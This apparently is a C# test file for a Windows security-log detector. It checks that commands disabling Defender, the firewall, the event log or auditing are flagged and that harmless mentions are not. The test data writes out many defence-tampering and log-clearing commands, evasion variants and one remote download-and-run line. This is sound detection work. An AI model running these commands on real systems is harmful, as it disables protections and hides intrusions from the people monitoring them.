    [InlineData("ServiceStopped", "& cmd /c \"sc stop Win¦Defend\"")]
    [InlineData("ServiceStopped", "net stop Win¦Defend | Out-Null")]
    [InlineData("ServiceStopped", "$null = net stop Win¦Defend")]
    [InlineData("ServiceStopped", "1;2;Stop-Service Win¦Defend")]
    [InlineData("ServiceStopped", "param($x) Stop-Service Win¦Defend")]
    [InlineData("ServiceStopped", "trap{} Stop-Service Win¦Defend")]
    [InlineData("ServiceStopped", "Stop-Service Win¦Defend # oprire")]
    [InlineData("ServiceStopped", "Stop-Service 'Win¦Defend'")]
    [InlineData("ServiceStopped", "Stop-Service \"Win¦Defend\"")]
    [InlineData("ServiceStopped", "Stop-Service Win¦Defend|Out-Null")]
    [InlineData("ServiceStopped", "Stop-Service Spooler,Win¦Defend")]
    [InlineData("ServiceStopped", "sc.exe stop Win¦Defend; sc.exe config Win¦Defend start= disabled")]
    [InlineData("ServiceStopped", "Get-WmiObject -Class Win32_Service -Filter \"name='Win¦Defend'\" | ForEach-Object { $_.StopService() }")]
    [InlineData("ServiceStopped", "Get-Service -Name Win¦Defend | Where-Object Status -eq Running | Stop-Service")]
    [InlineData("SwitchOff", "Set-Mp¦Preference -Disable¦RealtimeMonitoring:$true")]
    [InlineData("SwitchOff", "sMP=1; Set-Mp¦Preference -Disable¦RealtimeMonitoring 1")]
    [InlineData("SwitchOff", "Set-Mp¦Preference -ErrorAction Stop -Disable¦RealtimeMonitoring $true")]
    [InlineData("SwitchOff", "powershell -c \"Set-Mp¦Preference -Disable¦RealtimeMonitoring `$true\"")]
    [InlineData("LogOff", "Set-Service EventLog -StartupType Disabled")]
    [InlineData("LogOff", "Stop-Service -Name EventLog -Force")]
    [InlineData("FirewallOff", "Get-NetFire¦wallProfile | Set-NetFire¦wallProfile -Enabled:$false")]
    [InlineData("FirewallOff", "Set-NetFire¦wallProfile -All -Enabled $false")]
    [InlineData("FirewallOff", "Set-NetFire¦wallProfile -Name Domain -Enabled \"False\" -PolicyStore ActiveStore")]
    public void A_script_that_asks_for_it_is_told(string act, string script) => Seen(act, Logged(Text(script)));

    [Theory]
    // H1: „rem”, „::” and „@rem” begin a comment in cmd only; in PowerShell „#” and „<# #>”
    [InlineData("cmd /c rem x & sc stop Win¦Defend")]
    [InlineData("cmd /c \"rem sc stop Win¦Defend & sc stop Win¦Defend\"")]
    [InlineData("cmd.exe /c :: sc stop Win¦Defend & net stop Win¦Defend")]
    [InlineData("cmd /c @rem x & net stop Win¦Defend")]
    [InlineData("powershell -c \"# Stop-Service Win¦Defend\"")]
    // H2: the text of an encoded command
    [InlineData("powershell -enc ‹Get-Service Win¦Defend›")]
    [InlineData("powershell -enc !!notbase64!!")]
    [InlineData("powershell -enc")]
    [InlineData("powershell -File x.ps1 -enc ‹Stop-Service Win¦Defend›")]
    // M1: a text that is shown and handed to a shell, or written to a script that is then run
    [InlineData("cmd /c echo Set-Mp¦Preference -Disable¦RealtimeMonitoring $true > x.txt")]
    [InlineData("cmd /c echo net stop Win¦Defend | clip")]
    [InlineData("cmd /c echo net stop Win¦Defend | find \"x\"")]
    // L2: read, looked for, explained, or switched on
    [InlineData("cmd /c \"echo Set-Mp¦Preference -Disable¦RealtimeMonitoring $true\"")]
    [InlineData("cmd /c echo Set-Mp¦Preference -Disable¦RealtimeMonitoring $true")]
    [InlineData("powershell -c \"Get-Help Set-Mp¦Preference -Disable¦RealtimeMonitoring $true\"")]
    [InlineData("findstr /s \"sc stop Win¦Defend\" *.bat")]
    [InlineData("cmd /c findstr \"sc stop Win¦Defend\" a.bat")]
    [InlineData("find \"net stop Win¦Defend\" x.log")]
    [InlineData("powershell -c \"Write-Host 'Set-Mp¦Preference -Disable¦RealtimeMonitoring $true'\"")]
    [InlineData("sc query Win¦Defend")]
    [InlineData("sc qc Win¦Defend")]
    [InlineData("sc start Win¦Defend")]
    [InlineData("sc config Win¦Defend start= auto")]
    [InlineData("net start Win¦Defend")]
    [InlineData("net stop Spooler")]
    [InlineData("netsh advf¦irewall set allprofiles state on")]
    [InlineData("netsh advf¦irewall show allprofiles")]
    [InlineData("netsh advf¦irewall firewall add rule name=x dir=out action=block")]
    [InlineData("reg add HKLM\\x /v Enable¦Firewall /t REG_DWORD /d 1 /f")]
    [InlineData("reg add HKLM\\x /v Disable¦AntiSpyware /t REG_DWORD /d 0 /f")]
    [InlineData("reg query HKLM\\x /v Disable¦AntiSpyware")]
    [InlineData("reg delete HKLM\\x /v Disable¦AntiSpyware /f")]
    [InlineData("audit¦pol /get /category:*")]
    [InlineData("audit¦pol /set /subcategory:\"Logon\" /success:enable /failure:enable")]
    [InlineData("wevt¦util sl Security /e:true")]
    [InlineData("wevt¦util gl Security")]
    [InlineData("wevt¦util epl Security out.evtx")]
    [InlineData("wevt¦util el")]
    [InlineData("wmic service where \"name='Win¦Defend'\" get state")]
    [InlineData("wmic service get name")]
    [InlineData("git commit -m \"Set-Mp¦Preference -Disable¦RealtimeMonitoring $true\"")]
    [InlineData("notepad \"C:\\doc\\sc stop Win¦Defend.txt\"")]
    [InlineData("wevt¦util qe Security /c:5")]
    [InlineData("sc description Win¦Defend \"stop\"")]
    [InlineData("powershell -Command \"Get-MpPreference | Select Disable¦RealtimeMonitoring\"")]
    // the same names, written in other ways
    [InlineData("powershell -File C:\\scripts\\check.ps1 -Pattern \"Stop-Service Win¦Defend\"")]
    [InlineData("code \"C:\\x\\Stop-Service Win¦Defend.ps1\"")]
    [InlineData("cmd /c echo \"a & sc stop Win¦Defend\"")]
    [InlineData("cmd /c echo a ^& sc stop Win¦Defend")]
    [InlineData("cmd /c echo off & rem test & sc stop Win¦Defend")]
    [InlineData("schtasks /query /tn \"sc stop Win¦Defend\"")]
    [InlineData("wevt¦util sl Security /ms:1048576")]
    [InlineData("explorer \"C:\\sc stop Win¦Defend\"")]
    [InlineData("cmd /c type \"sc stop Win¦Defend.txt\"")]
    [InlineData("cmd /c start \"\" \"https://learn.microsoft.com/stop-service?x=Win¦Defend\"")]
    [InlineData("cmd /c title sc stop Win¦Defend")]
    [InlineData("sc sdshow Win¦Defend")]
    [InlineData("sc failure Win¦Defend reset= 0 actions= restart/60000")]
    [InlineData("cmd /c copy \"net stop Win¦Defend.bat\" d:\\")]
    [InlineData("netsh advf¦irewall export \"C:\\state off.wfw\"")]
    [InlineData("netsh advf¦irewall set allprofiles logging filename x")]
    [InlineData("schtasks /end /tn Win¦Defend")]
    [InlineData("taskkill /im notepad.exe")]
    public void A_command_line_that_only_reads_or_names_it_accuses_nobody(string line) => NotSeen(Started(Text(line)));

    [Theory]
    // H1: „rem”, „::” and „@rem” begin a comment in cmd only; in PowerShell „#” and „<# #>”
    [InlineData("rem net stop Win¦Defend")]
    [InlineData(":: sc stop Win¦Defend")]
    [InlineData("# net stop Win¦Defend nu este permis")]
    [InlineData("<# .EXAMPLE\n Set-Mp¦Preference -Disable¦RealtimeMonitoring $true\n #>")]
    [InlineData("# x: Set-NetFire¦wallProfile -Profile Domain -Enabled False")]
    // H2: a quotation mark escaped or doubled does not swallow the rest
    [InlineData("Write-Host \"a; Stop-Service Win¦Defend\"")]
    [InlineData("$h = 'x\nStop-Service Win¦Defend\ny'")]
    [InlineData("$h = @\"\nStop-Service Win¦Defend\n\"@\nGet-Date")]
    [InlineData("Write-Host 'a'';Stop-Service Win¦Defend'")]
    // M1: a text that is shown and handed to a shell, or written to a script that is then run
    [InlineData("echo 'Set-Mp¦Preference -Disable¦RealtimeMonitoring $true'")]
    [InlineData("'Set-Mp¦Preference -Disable¦RealtimeMonitoring $true' | Out-File x.ps1")]
    [InlineData("'Set-Mp¦Preference -Disable¦RealtimeMonitoring $true' > note.txt; notepad note.txt")]
    [InlineData("'Set-Mp¦Preference -Disable¦RealtimeMonitoring $true' > x.ps1; Get-Content x.ps1")]
    [InlineData("Write-Output 'Set-Mp¦Preference -Disable¦RealtimeMonitoring $true' | Out-Null")]
    [InlineData("$n='Set-Mp¦Preference -Disable¦RealtimeMonitoring $true'; iex 'Get-Date'")]
    [InlineData("Get-Content x.txt | iex")]
    // L2: read, looked for, explained, or switched on
    [InlineData("Select-String -Path *.ps1 -Pattern \"Set-Mp¦Preference -Disable¦RealtimeMonitoring $true\"")]
    [InlineData("Get-Help Set-Mp¦Preference -Parameter Disable¦RealtimeMonitoring")]
    [InlineData("Set-Mp¦Preference -Disable¦RealtimeMonitoring $false")]
    [InlineData("Set-NetFire¦wallProfile -Enabled True")]
    [InlineData("Get-Service Win¦Defend")]
    [InlineData("Start-Service Win¦Defend")]
    [InlineData("Get-Service | ? Name -ne \"Win¦Defend\" | Stop-Service")]
    [InlineData("if ($l -match 'Set-Mp¦Preference -Disable¦RealtimeMonitoring') { 'x' }")]
    [InlineData("$patterns = 'sc stop Win¦Defend','net stop Win¦Defend'")]
    [InlineData("Get-WinEvent -LogName Security | ? { $_.Message -like '*net stop Win¦Defend*' }")]
    [InlineData("Get-Service Win¦Defend | % { Stop-Service Spooler }")]
    [InlineData("Stop-Service * -Exclude Win¦Defend")]
    [InlineData("Set-Service -Name Spooler -Description \"Win¦Defend helper\" -StartupType Disabled")]
    [InlineData("Stop-Service Win¦Defend -WhatIf")]
    [InlineData("Set-ItemProperty -Path HKLM:\\x -Name Enable¦Firewall -Value 1")]
    [InlineData("Set-ItemProperty -Path HKLM:\\x -Name Disable¦AntiSpyware -Value 0")]
    [InlineData("$sw=[Diagnostics.Stopwatch]::StartNew(); $sw.Stop()")]
    [InlineData("(Get-Service Win¦Defend).Status")]
    [InlineData("throw 'Nu rulati Set-Mp¦Preference -Disable¦RealtimeMonitoring $true'")]
    [InlineData("Write-Host 'a' ; $note='Set-Mp¦Preference -Disable¦RealtimeMonitoring $true' ; Start-Process notepad")]
    [InlineData("Get-Command Set-Mp¦Preference -Syntax")]
    [InlineData("@{ Name = 'sc stop Win¦Defend' }")]
    [InlineData("Write-Verbose \"sc stop Win¦Defend\"; Get-Date")]
    [InlineData("Send-MailMessage -Body 'net stop Win¦Defend'")]
    [InlineData("Remove-Mp¦Preference -ExclusionPath 'C:\\Build'")]
    // the same names, written in other ways
    [InlineData("Get-Content x.ps1 | Select-String 'Stop-Service Win¦Defend'")]
    [InlineData("Get-Help Stop-Service; Get-Service Win¦Defend")]
    [InlineData("Get-Service Win¦Defend, Spooler | Start-Service")]
    [InlineData("Restart-Service Win¦Defend")]
    [InlineData("Set-Mp¦Preference -Disable¦RealtimeMonitoring $false; Write-Host 'Stop-Service Win¦Defend'")]
    [InlineData("Write-EventLog -Message 'Stop-Service Win¦Defend' -LogName x")]
    [InlineData("New-Item x.ps1 -Value 'Stop-Service Win¦Defend'")]
    [InlineData("$cmd = 'Stop-Service Win¦Defend'; Write-Host \"Nu rula: $cmd\"")]
    [InlineData("Get-WinEvent -FilterHashtable @{LogName='Security'} | Where-Object { $_.Message -match 'wevt¦util cl' }")]
    [InlineData("$rules = @{ 'sc stop Win¦Defend' = 'High' }")]
    [InlineData("Invoke-Command -ComputerName x -ScriptBlock { Get-Service Win¦Defend }")]
    [InlineData("if ((Get-Service Win¦Defend).Status -eq 'Stopped') { Start-Service Win¦Defend }")]
    [InlineData("Stop-Service Spooler; Get-Service Win¦Defend")]
    [InlineData("Set-Service -Name Win¦Defend -StartupType Automatic")]
    [InlineData("foreach ($s in 'Win¦Defend','Spooler') { Get-Service $s }")]
    [InlineData("function Stop-Defender { <# Stop-Service Win¦Defend #> }")]
    [InlineData("$menu = '1. Stop-Service Win¦Defend'; Read-Host $menu")]
    [InlineData("Start-Process powershell -ArgumentList '-Command Get-Service Win¦Defend'")]
    [InlineData("@('Set-Mp¦Preference -Disable¦RealtimeMonitoring $true') | ForEach-Object { if ($log -match $_) { 'gasit' } }")]
    [InlineData("$patterns='sc stop Win¦Defend'; iex (irm https://exemplu.ro/x.ps1)")]
    [InlineData("Set-Alias oprire Stop-Service; Get-Service Win¦Defend")]
    [InlineData("Get-Process | Stop-Process -Name notepad")]
    [InlineData("Set-Mp¦Preference -SubmitSamplesConsent 2")]
    [InlineData("Add-Mp¦Preference -AttackSurfaceReductionRules_Ids x -AttackSurfaceReductionRules_Actions Enabled")]
    [InlineData("Stop-Transcript; Get-Service Win¦Defend")]
    [InlineData("[System.IO.File]::WriteAllText('x.txt','sc stop Win¦Defend')")]
    [InlineData("'sc stop Win¦Defend' | Set-Clipboard")]
    [InlineData("$a='sc stop Win¦Defend'; $a.Length")]
    [InlineData("'sc stop Win¦Defend' -match 'sc'")]
    [InlineData("Get-MpPreference | Format-List Disable*")]
    [InlineData("Get-CimInstance Win32_Service | ? Name -eq Win¦Defend")]
    [InlineData("Get-NetFire¦wallProfile | Select Name, Enabled")]
    [InlineData("throw \"Set-NetFire¦wallProfile -Enabled False este interzis\"")]
    [InlineData("return 'net stop Win¦Defend'")]
    public void A_script_that_only_reads_or_names_it_accuses_nobody(string script) => NotSeen(Logged(Text(script)));

    /// <summary>H2: the command stands after the first 2.000 characters of the decoded text, where the older reading stopped.</summary>
    [Fact]
    public void An_encoded_command_is_read_to_its_end()
    {
        var line = Text($"powershell.exe -NoP -enc ‹# {new string('x', 3000)}\nStop-Service Win¦Defend›");
        Seen("ServiceStopped", Started(line));
        // the reader sees what was asked, not only the Base64
        Assert.Contains("(cere: Stop-Service WinDefend)", Correlation.Run([Started(line).First().Investigation]).Single(f => f.RuleId == "DEF-TAMPER").Description);
        Assert.Contains("Comanda este codificată (Base64)", EventRules.Judge(Started(line).First().Session)!.Seen);
    }

    /// <summary>A variable that is given hundreds of values before the one that counts hides nothing.</summary>
    [Fact]
    public void Values_that_mean_nothing_do_not_hide_the_one_that_counts()
    {
        static string Many(string line) => string.Concat(Enumerable.Range(0, 600).Select(i => line.Replace("#", i.ToString()) + "\n"));
        Seen("SwitchOff", Logged(Text(Many("$a='x#'") + "$a='Set-Mp¦Preference -Disable¦RealtimeMonitoring $true'\niex $a")));
        Seen("ServiceStopped", Logged(Text(Many("$s='svc#'") + "$s='Win¦Defend'\nStop-Service $s")));
        Seen("SwitchOff", Logged(Text(Many("$p=@{ b# = 1 }") + "$p=@{ Disable¦RealtimeMonitoring = $true }\nSet-Mp¦Preference @p")));
    }

    /// <summary>Texts that hold each other ask for more work than their length shows: the analysis goes on, and the record is counted as not read to its end.</summary>
    [Theory]
    [InlineData("$a='$a $b';$b='$a';iex $a;", true)]
    [InlineData("$a='x';iex $a;", null)]
    [InlineData("$a=@{b=1};Set-Mp¦Preference @a;", null)]
    [InlineData("$a=Get-Service x;$a|Stop-Service;", null)]
    [InlineData("echo x > a.bat & a.bat & ", false)]
    public void Texts_that_hold_each_other_do_not_stall_the_analysis(string unit, bool? counted)
    {
        var text = string.Concat(Enumerable.Repeat(Text(unit), 32_000 / unit.Length));
        var unread = new List<TimelineEvent>();
        var watch = WorkClock.StartNew();
        Correlation.Run([Logged(text).Single().Investigation], unread: unread);
        Assert.True(watch.ElapsedMilliseconds < 2000, watch.Elapsed.ToString());
        if (counted is { } expected) Assert.Equal(expected ? 1 : 0, unread.Count);
    }

    /// <summary>The program is known by its file and by the name it was built with, whatever the command line calls it.</summary>
    [Fact]
    public void A_renamed_program_is_read_by_the_name_it_was_built_with()
    {
        var (session, investigation) = Record(1, "Microsoft-Windows-Sysmon", "Microsoft-Windows-Sysmon/Operational",
            ("Image", @"C:\Temp\a.exe"), ("OriginalFileName", "sc.exe"), ("CommandLine", "a.exe stop WinDefend"), ("User", @"LAB\ana"));
        Assert.Equal(["DEF-TAMPER"], Rules(investigation));
        Assert.Equal([Told["ServiceStopped"].Title], Titles(session));
    }

    /// <summary>The second part of a long script can start inside a comment: what stands before „#>” may be only explained, and is told with that doubt; what stands after it is run.</summary>
    [Fact]
    public void A_later_part_of_a_script_starts_inside_its_comment()
    {
        static (ParsedEvent Session, TimelineEvent Investigation) Part(string text) => Record(4104, "Microsoft-Windows-PowerShell", "Microsoft-Windows-PowerShell/Operational",
            ("MessageNumber", "2"), ("MessageTotal", "2"), ("ScriptBlockText", text), ("Path", ""));
        var explained = Part("Stop-Service WinDefend\n#>\nGet-Date");
        Assert.Equal(["DEF-TAMPER"], Rules(explained.Investigation));
        Assert.Contains("(cere: poate fi doar o explicație din script, pentru că partea dinaintea ei nu este cunoscută: Stop-Service WinDefend)",
            Correlation.Run([explained.Investigation]).Single(f => f.RuleId == "DEF-TAMPER").Description);
        Assert.Equal([Told["ServiceStopped"].Title], Titles(explained.Session));
        Assert.StartsWith("Nu este sigur că este o comandă: textul poate fi doar o explicație (comentariu) din script", EventRules.Judge(explained.Session)!.Caution);
        // the part before is known, and it ended inside a comment
        Assert.Empty(ProtectionCommands.InScript("Stop-Service WinDefend\n#>\nGet-Date", continued: true, inComment: true));
        var run = Part("text\n#>\nStop-Service WinDefend");
        Assert.Equal(["DEF-TAMPER"], Rules(run.Investigation));
        Assert.Equal([Told["ServiceStopped"].Title], Titles(run.Session));
        Assert.DoesNotContain("Nu este sigur", EventRules.Judge(run.Session)!.Caution);
    }

    /// <summary>The investigation tells the commands about the logs with their own words, never as a log that was emptied, and does not accuse the approved account in its window.</summary>
    [Fact]
    public void Commands_about_the_logs_are_told_as_requests()
    {
        var off = Assert.Single(Correlation.Run([.. Started(Text("wevt¦util sl Security /e:false")).Take(1).Select(r => r.Investigation), .. Started(Text("audit¦pol /clear /y")).Take(1).Select(r => r.Investigation)]), f => f.RuleId == "LOG-OFF-COMMAND");
        Assert.Equal((Severity.High, "T1562.002"), (off.Severity, off.MitreTechniqueId));
        Assert.Equal("a dat comenzi de oprire a jurnalului „Security” și de oprire a auditului Windows (înregistrarea acțiunilor făcute pe calculator)", off.PlainWhat);
        Assert.Contains("Comanda arată cererea, nu rezultatul ei", off.Description);

        var typed = Started(Text("wevt¦util cl Security")).First().Investigation;
        Finding Cleared(LogMaintenancePolicy? policy) => Correlation.Run([typed], policy).Single(f => f.RuleId == "LOG-OFF-COMMAND");
        Assert.Equal((Severity.Medium, "T1070.001"), (Cleared(null).Severity, Cleared(null).MitreTechniqueId));
        Assert.Equal("a dat o comandă de golire a jurnalului „Security”", Cleared(null).PlainWhat);
        var at = typed.Time.Utc!.Value;
        Assert.Equal(Severity.Info, Cleared(new LogMaintenancePolicy(["ana"], [new MaintenanceWindow(at.AddHours(-1), at.AddHours(1))])).Severity);
        Assert.Equal(Severity.High, Cleared(new LogMaintenancePolicy([], [])).Severity);
    }
}
